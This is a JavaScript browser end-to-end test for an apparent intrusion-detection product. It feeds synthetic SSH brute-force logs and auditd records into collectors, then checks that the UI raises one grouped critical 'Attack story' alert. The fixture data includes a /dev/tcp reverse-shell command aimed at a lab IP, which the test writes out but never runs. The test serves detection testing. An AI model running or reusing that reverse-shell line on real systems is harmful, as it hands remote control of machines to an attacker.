// Browser end-to-end test for H4 part 1: password guessing over SSH, a successful login, then a reverse shell by the
// same user on the same machine (SSH collector + auditd collector) -> ONE critical "Attack story" alert; the three
// reverse-shell processes of one action are grouped into one alert.
import { execFileSync } from 'node:child_process'
import { mkdtempSync, readFileSync, writeFileSync } from 'node:fs'
import { createRequire } from 'node:module'
import { dirname, join } from 'node:path'
import { tmpdir } from 'node:os'
const { chromium } = createRequire(import.meta.url)('playwright')

const [url, tokensFile, screenshot] = process.argv.slice(2)
const tokens = JSON.parse(readFileSync(tokensFile, 'utf8'))
const ssh = JSON.parse(readFileSync(join(dirname(tokensFile), 'collector.json'), 'utf8'))
const auditd = JSON.parse(readFileSync(join(dirname(tokensFile), 'collector-auditd.json'), 'utf8'))
const results = []
const check = (name, ok) => { results.push([name, ok]); console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}`) }
const work = mkdtempSync(join(tmpdir(), 'sentinel-e2e-story-'))
const run = (script, args) => execFileSync(process.env.E2E_PYTHON, [join(process.env.E2E_ROOT, script), '--api', process.env.E2E_API,
  '--tenant', 'tenant_default', ...args], { encoding: 'utf8' })

// 1. SSH: 4 wrong passwords, then success, for labvictim from Kali (host e2e-vm)
const base = Math.floor(Date.now() / 1000) - 120
const journal = [0, 1, 2, 3].map(i => ({ MESSAGE: `Failed password for labvictim from 192.168.159.145 port ${40000 + i} ssh2`, i }))
  .concat([{ MESSAGE: 'Accepted password for labvictim from 192.168.159.145 port 40010 ssh2', i: 5 }])
  .map(({ MESSAGE, i }) => JSON.stringify({ MESSAGE, SYSLOG_IDENTIFIER: 'sshd-session', _HOSTNAME: 'e2e-vm', __CURSOR: `s=story;i=${i}`,
    __REALTIME_TIMESTAMP: String((base + i * 5) * 1_000_000) }))
writeFileSync(join(work, 'journal.json'), journal.join('\n') + '\n')

// 2. auditd: one reverse-shell action = three processes (bash -c, timeout, bash -i), user labvictim (auid 1001)
const hex = s => Buffer.from(s).toString('hex').toUpperCase()
const shell = 'bash -i >& /dev/tcp/192.168.159.145/4444 0>&1'
const lines = []
;[["bash", "-c", `timeout 2 bash -c '${shell}'`], ["timeout", "2", "bash", "-c", shell], ["bash", "-c", shell]].forEach((args, n) => {
  const head = `msg=audit(${base + 60 + n}.000:${900 + n}):`
  lines.push(`type=SYSCALL ${head} arch=c000003e syscall=59 success=yes exit=0 ppid=${700 + n} pid=${701 + n} auid=1001 uid=1001 euid=1001 tty=pts0 ses=3 comm="${args[0]}" exe="/usr/bin/${args[0]}" key="sentinel_exec"\x1dAUID="labvictim" UID="labvictim" EUID="labvictim"`)
  lines.push(`type=EXECVE ${head} argc=${args.length} ` + args.map((a, i) => `a${i}=${/[\s"']/.test(a) ? hex(a) : `"${a}"`}`).join(' '))
  lines.push(`type=CWD ${head} cwd="/home/labvictim"`)
  lines.push(`type=PROCTITLE ${head} proctitle=${hex(args.join('\0'))}`)
})
writeFileSync(join(work, 'audit.log'), lines.join('\n') + '\n')

const browser = await chromium.launch()
const page = await browser.newPage({ viewport: { width: 1400, height: 1200 } })
const pageErrors = []
page.on('pageerror', error => pageErrors.push(error.message))
page.on('console', message => { if (message.type() === 'error' && !message.text().startsWith('Failed to load resource')) pageErrors.push(message.text()) })
try {
  check('SSH collector: guessing then login', run('tools/collector/ssh_collector.py', ['--key-id', ssh.key_id,
    '--private-key-file', ssh.key_file, '--input-file', join(work, 'journal.json')]).includes('accepted=5'))
  check('auditd collector: the reverse-shell action', run('tools/collector/auditd_collector.py', ['--key-id', auditd.key_id,
    '--private-key-file', auditd.key_file, '--host', 'e2e-vm', '--input-file', join(work, 'audit.log')]).includes('accepted=3'))

  await page.goto(`${url}/#threat-detection`)
  await page.getByLabel('Tenant ID').fill('tenant_default')
  await page.getByLabel('Access token').fill(tokens.user_analyst)
  await page.getByRole('button', { name: 'Sign in' }).click()
  const queue = page.locator('section.panel').first()
  const story = queue.getByRole('cell', { name: 'Attack story: password guessed, then suspicious activity' })
  await story.first().waitFor({ timeout: 10000 })
  check('exactly one attack-story alert', await story.count() === 1)
  check('one reverse-shell alert for the one action', await queue.getByRole('cell', { name: 'Reverse shell command', exact: true }).count() === 1)
  await story.first().click()
  const drawer = page.getByRole('dialog').first()
  await drawer.getByText('Why it fired').waitFor()
  const text = await drawer.textContent()
  check('story: critical, user, machine, attacker IP and the earlier login alert',
    text.includes('critical') && text.includes('labvictim') && text.includes('e2e-vm') && text.includes('192.168.159.145') &&
    text.includes('drl_sentinel_auth_success_after_failures'))
  check('story: grouped occurrences shown', text.includes('Occurrences') && text.includes('repeats grouped'))
  if (screenshot) await page.screenshot({ path: screenshot, fullPage: true })
  check('no page errors', pageErrors.length === 0)
  if (pageErrors.length) console.log(pageErrors.join('\n'))
} catch (error) {
  check(`unexpected error: ${error.message.split('\n')[0]}`, false)
} finally {
  await browser.close()
}
const failed = results.filter(([, ok]) => !ok).length
console.log(`\n${results.length - failed} passed, ${failed} failed`)
process.exit(failed ? 1 : 0)
